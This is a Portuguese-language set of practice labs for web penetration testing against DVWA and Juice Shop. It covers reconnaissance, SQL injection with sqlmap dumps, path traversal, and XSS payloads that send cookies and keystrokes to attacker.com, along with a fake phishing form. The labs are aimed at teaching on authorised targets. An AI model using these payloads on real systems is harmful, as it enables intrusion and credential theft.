# Laboratórios Práticos

## 📋 Índice
- [Como Usar Este Guia](#como-usar-este-guia)
- [Laboratório 1: Setup Inicial](#laboratório-1-setup-inicial)
- [Laboratório 2: Reconhecimento](#laboratório-2-reconhecimento)
- [Laboratório 3: SQL Injection](#laboratório-3-sql-injection)
- [Laboratório 4: XSS](#laboratório-4-xss)
- [Laboratório 5: Broken Access Control](#laboratório-5-broken-access-control)
- [Laboratório 6: Testes de Criptografia](#laboratório-6-testes-de-criptografia)
- [Projeto Final](#projeto-final)

## Como Usar Este Guia

### ⚠️ AVISO IMPORTANTE

Todos os laboratórios devem ser realizados APENAS em:
- ✅ Ambientes locais próprios
- ✅ VMs isoladas
- ✅ Aplicações de prática autorizadas (DVWA, Juice Shop, etc.)
- ✅ Plataformas legais (HackTheBox, TryHackMe, etc.)

❌ NUNCA teste em sites reais sem autorização explícita!

### Preparação

1. Instalar VirtualBox ou VMware
2. Baixar Kali Linux
3. Configurar rede (NAT ou Bridged)
4. Instalar aplicações vulneráveis

## Laboratório 1: Setup Inicial

### Objetivo
Configurar ambiente completo de testes de segurança.

### Pré-requisitos
- VirtualBox instalado
- 8GB RAM disponível
- 50GB espaço em disco

### Passo a Passo

#### 1. Instalar Kali Linux

```bash
# Download
https://www.kali.org/get-kali/#kali-virtual-machines

# Credenciais padrão:
# Usuário: kali
# Senha: kali

# Primeiro boot - atualizar
sudo apt update && sudo apt upgrade -y
```

#### 2. Instalar DVWA

```bash
# Usando Docker (recomendado)
sudo apt install docker.io -y
sudo systemctl start docker
sudo systemctl enable docker

# Baixar e executar DVWA
sudo docker pull vulnerables/web-dvwa
sudo docker run -d -p 80:80 vulnerables/web-dvwa

# Acessar
firefox http://localhost
```

**Configuração do DVWA:**
```
1. Acessar http://localhost
2. Login: admin / password
3. Clicar em "Create / Reset Database"
4. Fazer login novamente
5. DVWA Security: Low (para começar)
```

#### 3. Configurar Burp Suite

```bash
# Já vem instalado no Kali
burpsuite

# Configurar proxy no navegador:
# 1. Firefox > Settings > Network Settings
# 2. Manual proxy configuration
# 3. HTTP Proxy: 127.0.0.1, Port: 8080
# 4. ✓ Also use this proxy for HTTPS

# Importar certificado:
# 1. Abrir http://burp (com proxy ativo)
# 2. Download "CA Certificate"
# 3. Firefox > Settings > Privacy & Security
# 4. Certificates > View Certificates > Import
# 5. Selecionar arquivo baixado
# 6. ✓ Trust this CA to identify websites
```

#### 4. Testar Configuração

```bash
# Teste 1: Nmap
nmap localhost

# Teste 2: Burp interceptando
# 1. Ativar intercept no Burp
# 2. Acessar qualquer site
# 3. Verificar se requisição aparece no Burp

# Teste 3: DVWA acessível
curl http://localhost

# Se tudo funcionou: Setup concluído! ✓
```

### Checklist
- [ ] Kali Linux instalado e atualizado
- [ ] DVWA rodando em Docker
- [ ] Burp Suite configurado
- [ ] Proxy do navegador funcionando
- [ ] Certificado do Burp importado

---

## Laboratório 2: Reconhecimento

### Objetivo
Aprender técnicas de coleta de informações sobre alvos.

### Ambiente
- DVWA em http://localhost
- Kali Linux

### Exercício 2.1: Scan de Portas

```bash
# 1. Scan básico
nmap localhost

# Questões:
# - Quais portas estão abertas?
# - Que serviços estão rodando?

# 2. Scan de versões
nmap -sV localhost

# 3. Scan completo
nmap -A -T4 localhost

# 4. Scripts de vulnerabilidade
nmap --script vuln localhost

# Documentar resultados em relatório
```

### Exercício 2.2: Enumeração Web

```bash
# 1. Identificar tecnologias
whatweb http://localhost

# 2. Buscar diretórios
gobuster dir -u http://localhost -w /usr/share/wordlists/dirb/common.txt

# 3. Nikto scan
nikto -h http://localhost

# 4. Analisar headers
curl -I http://localhost

# Questões:
# - Que tecnologias estão sendo usadas?
# - Quais diretórios foram encontrados?
# - Há headers de segurança?
# - Há vulnerabilidades óbvias?
```

### Exercício 2.3: Spider com Burp Suite

```
1. Abrir Burp Suite
2. Configurar proxy no navegador
3. Target > Site map
4. Adicionar http://localhost ao scope
5. Spider > Control > Spider is running
6. Navegar manualmente pelo DVWA
7. Ver todas as URLs descobertas em Site Map

Questões:
- Quantos endpoints foram descobertos?
- Há parâmetros interessantes?
- Algum endpoint parece vulnerável?
```

### Desafio
Criar um relatório de reconhecimento completo incluindo:
- Portas e serviços
- Tecnologias identificadas
- Estrutura de diretórios
- Possíveis vetores de ataque

---

## Laboratório 3: SQL Injection

### Objetivo
Identificar e explorar vulnerabilidades de SQL Injection.

### Ambiente
DVWA > SQL Injection (Security: Low)

### Exercício 3.1: Identificação Manual

```bash
# Acessar: http://localhost/vulnerabilities/sqli/

# Teste 1: Entrada normal
User ID: 1
Submit

# Teste 2: Aspas simples
User ID: 1'
Submit
# Erro SQL? = Vulnerável!

# Teste 3: OR 1=1
User ID: 1' OR '1'='1
Submit
# Retorna todos os usuários? = Confirmado!

# Teste 4: UNION SELECT
User ID: 1' UNION SELECT NULL, NULL--
Submit
```

### Exercício 3.2: Exploração com SQLMap

```bash
# 1. Capturar requisição no Burp
# 2. Salvar em arquivo request.txt

# 3. Testar com SQLMap
sqlmap -u "http://localhost/vulnerabilities/sqli/?id=1&Submit=Submit#" \
    --cookie="security=low; PHPSESSID=seu_session_id" \
    --dbs

# 4. Listar tabelas
sqlmap -u "http://localhost/vulnerabilities/sqli/?id=1&Submit=Submit#" \
    --cookie="security=low; PHPSESSID=seu_session_id" \
    -D dvwa --tables

# 5. Dump da tabela users
sqlmap -u "http://localhost/vulnerabilities/sqli/?id=1&Submit=Submit#" \
    --cookie="security=low; PHPSESSID=seu_session_id" \
    -D dvwa -T users --dump
```

### Exercício 3.3: Diferentes Técnicas

**Boolean-based Blind:**
```sql
1' AND '1'='1   -- Retorna resultado
1' AND '1'='2   -- Não retorna resultado
```

**Time-based Blind:**
```sql
1' AND SLEEP(5)--   -- Delay de 5 segundos
```

**UNION-based:**
```sql
-- Descobrir número de colunas
1' ORDER BY 1--
1' ORDER BY 2--
1' ORDER BY 3--  -- Erro? Tem 2 colunas

-- Extrair dados
1' UNION SELECT user(), database()--
1' UNION SELECT username, password FROM users--
```

### Exercício 3.4: Aumentar Dificuldade

```
# Mudar para Medium:
DVWA Security: Medium

# Tentar os mesmos ataques
# O que mudou?
# Como contornar?
```

### Desafio
1. Extrair todos os usuários e senhas
2. Quebrar os hashes MD5 (use crackstation.net)
3. Fazer login com as credenciais descobertas
4. Escrever relatório de vulnerabilidade

---

## Laboratório 4: XSS

### Objetivo
Identificar e explorar Cross-Site Scripting.

### Ambiente
DVWA > XSS (Reflected) e XSS (Stored)

### Exercício 4.1: XSS Refletido

```javascript
// DVWA > XSS (Reflected)

// Teste 1: Básico
<script>alert('XSS')</script>

// Teste 2: Event handlers
<img src=x onerror=alert('XSS')>

// Teste 3: Sem <script>
<img src=x onerror=fetch('http://attacker.com/steal?cookie='+document.cookie)>

// Teste 4: SVG
<svg onload=alert('XSS')>

// Teste 5: Bypass de filtros
<ScRiPt>alert('XSS')</sCrIpT>
<script>alert(String.fromCharCode(88,83,83))</script>
```

### Exercício 4.2: XSS Armazenado

```javascript
// DVWA > XSS (Stored)

// Mais perigoso - afeta todos os usuários!

// Teste 1: Cookie stealing
<script>
fetch('http://attacker.com/steal?cookie=' + document.cookie);
</script>

// Teste 2: Keylogger
<script>
document.onkeypress = function(e) {
    fetch('http://attacker.com/log?key=' + e.key);
}
</script>

// Teste 3: Phishing
<script>
document.body.innerHTML = '<h1>Session expired</h1><form action="http://attacker.com/phish" method="POST">Username: <input name="user"><br>Password: <input type="password" name="pass"><br><input type="submit" value="Login"></form>';
</script>
```

### Exercício 4.3: DOM-based XSS

```javascript
// DVWA > XSS (DOM)

// Payload na URL
#<script>alert('XSS')</script>

// Examinar código fonte
// Ver como o JavaScript processa a entrada
```

### Exercício 4.4: Filtros e Bypass

```
# Aumentar para Medium/High
# Tentar bypasses:

// HTML entities
&lt;script&gt;alert('XSS')&lt;/script&gt;

// Encoding
%3Cscript%3Ealert('XSS')%3C/script%3E

// Case variation
<ScRiPt>alert('XSS')</sCrIpT>

// Event handlers
<img src=x onerror=alert(1)>
<body onload=alert(1)>
<svg onload=alert(1)>

// Without parentheses
<script>alert`XSS`</script>
```

### Desafio
1. Encontrar 5 payloads diferentes que funcionam
2. Criar payload que rouba cookies
3. Testar em diferentes níveis de segurança
4. Documentar bypasses bem-sucedidos

---

## Laboratório 5: Broken Access Control

### Objetivo
Explorar falhas de controle de acesso.

### Ambiente
DVWA + Juice Shop

### Exercício 5.1: IDOR em DVWA

```bash
# DVWA > File Inclusion

# URL normal:
http://localhost/vulnerabilities/fi/?page=include.php

# Teste 1: Path traversal
http://localhost/vulnerabilities/fi/?page=../../../../../../etc/passwd

# Teste 2: Ver arquivo do próprio sistema
http://localhost/vulnerabilities/fi/?page=../../../../../../var/www/html/config.inc.php
```

### Exercício 5.2: Parameter Tampering

```bash
# Usar Burp Suite

# 1. Interceptar requisição
# 2. Modificar parâmetros:

# Original:
GET /perfil?user_id=5

# Modificado:
GET /perfil?user_id=1   # Ver admin?
GET /perfil?user_id=2   # Ver outro usuário?

# Testar:
POST /atualizar-perfil
{
    "user_id": 5,        # Seu ID
    "email": "novo@email.com"
}

# Modificado:
POST /atualizar-perfil
{
    "user_id": 1,        # ID do admin!
    "email": "hack@evil.com"
}
```

### Exercício 5.3: Privilege Escalation

```bash
# Juice Shop: http://localhost:3000

# Desafio: Acessar painel admin sem ser admin

# 1. Criar conta normal
# 2. Inspecionar cookies/tokens
# 3. Tentar acessar /admin ou /administration
# 4. Analisar respostas
# 5. Modificar parâmetros de role/permission
```

### Exercício 5.4: Forced Browsing

```bash
# Testar URLs "ocultas"

http://localhost/admin
http://localhost/admin.php
http://localhost/administrator
http://localhost/wp-admin
http://localhost/phpmyadmin
http://localhost/backup
http://localhost/config

# Usar ferramenta:
gobuster dir -u http://localhost -w /usr/share/wordlists/dirb/common.txt
```

### Desafio
1. Acessar área admin sem ser admin
2. Modificar dados de outro usuário
3. Escalar privilégios através de parameter tampering
4. Documentar cada vulnerabilidade encontrada

---

## Laboratório 6: Testes de Criptografia

### Objetivo
Identificar falhas criptográficas.

### Exercício 6.1: Quebrar Hashes

```bash
# Hashes comuns para praticar:

# MD5
echo -n "senha123" | md5sum
# 482c811da5d5b4bc6d497ffa98491e38

# Usar crackstation.net ou hashcat
hashcat -m 0 -a 0 hash.txt rockyou.txt

# SHA1
echo -n "senha123" | sha1sum

# MD5 do DVWA
# Após extrair senhas com SQL Injection:
# 5f4dcc3b5aa765d61d8327deb882cf99 = password
# 8d3533d75ae2c3966d7e0d4fcc69216b = abc123
```

### Exercício 6.2: Weak Encryption

```python
# Criar script vulnerável
# weak_encryption.py

import base64

def encrypt(data):
    # "Criptografia" fraca - apenas base64
    return base64.b64encode(data.encode()).decode()

def decrypt(data):
    return base64.b64decode(data.encode()).decode()

# Teste
senha = "minha_senha_secreta"
encrypted = encrypt(senha)
print(f"Encrypted: {encrypted}")
# Facilmente reversível!
print(f"Decrypted: {decrypt(encrypted)}")
```

### Exercício 6.3: Insecure Communication

```bash
# Usar Wireshark para capturar tráfego HTTP

# 1. Iniciar captura
sudo wireshark

# 2. Filtrar HTTP
http

# 3. Fazer login em site HTTP
# (usar DVWA ou criar aplicação local)

# 4. Ver credenciais em texto claro!

# Lição: Sempre use HTTPS
```

### Exercício 6.4: SSL/TLS Testing

```bash
# Testar configuração SSL

# 1. testssl.sh
git clone https://github.com/drwetter/testssl.sh.git
cd testssl.sh
./testssl.sh https://site-teste.com

# 2. SSLLabs (online)
https://www.ssllabs.com/ssltest/

# 3. nmap SSL scripts
nmap --script ssl-enum-ciphers -p 443 site-teste.com

# Procurar por:
# - Protocolos fracos (SSLv2, SSLv3, TLS 1.0)
# - Cifras fracas
# - Certificados expirados
```

### Desafio
1. Quebrar 10 hashes MD5 diferentes
2. Identificar algoritmo de hash apenas olhando o hash
3. Capturar credenciais em tráfego HTTP
4. Criar relatório de teste SSL/TLS

---

## Projeto Final

### Objetivo
Realizar auditoria de segurança completa em aplicação vulnerável.

### Cenário
Você foi contratado para fazer teste de penetração no Juice Shop.

### Tarefas

#### Fase 1: Reconhecimento (1-2 horas)
```bash
# 1. Instalar Juice Shop
docker run -d -p 3000:3000 bkimminich/juice-shop

# 2. Mapear aplicação
# - Usar Spider do Burp/ZAP
# - Documentar endpoints
# - Identificar tecnologias
# - Listar funcionalidades

# 3. Identificar superfície de ataque
# - Formulários
# - APIs
# - Upload de arquivos
# - Autenticação
```

#### Fase 2: Análise de Vulnerabilidades (2-3 horas)
```
Testar para:
1. SQL Injection
2. XSS (Reflected, Stored, DOM)
3. Broken Access Control
4. Sensitive Data Exposure
5. Security Misconfiguration
6. Broken Authentication

Documentar cada teste:
- URL/endpoint
- Payload usado
- Resultado
- Evidência (screenshot)
```

#### Fase 3: Exploração (2-3 horas)
```
Explorar vulnerabilidades encontradas:

1. SQL Injection
   - Extrair dados do banco
   - Bypass de autenticação

2. XSS
   - Criar payloads funcionais
   - Demonstrar impacto

3. Broken Access Control
   - Acessar áreas restritas
   - Escalar privilégios

4. Etc.
```

#### Fase 4: Relatório (2-3 horas)

**Estrutura do Relatório:**

```markdown
# Relatório de Teste de Penetração

## 1. Sumário Executivo
- Escopo
- Metodologia
- Resumo de achados
- Risco geral

## 2. Vulnerabilidades Encontradas

### Vulnerabilidade #1: SQL Injection
**Severidade:** Crítica
**URL:** http://localhost:3000/api/products
**Descrição:** Endpoint vulnerável a SQL Injection...
**Prova de Conceito:**
```sql
1' OR '1'='1
```
**Impacto:** Acesso completo ao banco de dados
**Recomendação:** Usar prepared statements
**Evidências:** [screenshots]

[Repetir para cada vulnerabilidade]

## 3. Conclusão
- Resumo
- Recomendações gerais
- Prioridades

## 4. Anexos
- Logs
- Screenshots
- Payloads usados
```

### Critérios de Avaliação

- [ ] Reconhecimento completo (20 pontos)
- [ ] Identificou pelo menos 5 vulnerabilidades diferentes (30 pontos)
- [ ] Explorou vulnerabilidades com sucesso (30 pontos)
- [ ] Relatório profissional e completo (20 pontos)

### Entrega
- Relatório em PDF
- Evidências (screenshots)
- Scripts/payloads usados

---

## Recursos Adicionais

### Plataformas para Praticar

1. **HackTheBox** - https://www.hackthebox.com/
2. **TryHackMe** - https://tryhackme.com/
3. **PentesterLab** - https://pentesterlab.com/
4. **PortSwigger Academy** - https://portswigger.net/web-security
5. **Hacker101 CTF** - https://ctf.hacker101.com/

### CTFs (Capture The Flag)

1. **picoCTF** - Nível iniciante
2. **OverTheWire** - Wargames
3. **Root-Me** - Desafios variados
4. **VulnHub** - VMs vulneráveis

### Certificações

Para aprofundar seus estudos:
- **CEH** (Certified Ethical Hacker)
- **OSCP** (Offensive Security Certified Professional)
- **CompTIA Security+**
- **eJPT** (eLearnSecurity Junior Penetration Tester)

---

## 🎯 Dicas Finais

1. **Documente Tudo**: Faça anotações durante os testes
2. **Seja Metódico**: Siga um processo consistente
3. **Pratique Regularmente**: Dedicação > Intensidade
4. **Participe de CTFs**: Excelente para aprender
5. **Leia Write-ups**: Aprenda com soluções de outros
6. **Seja Ético**: NUNCA teste sem autorização

**Boa sorte nos seus estudos! 🚀**

---

**Voltar para:** [README Principal](../README.md)

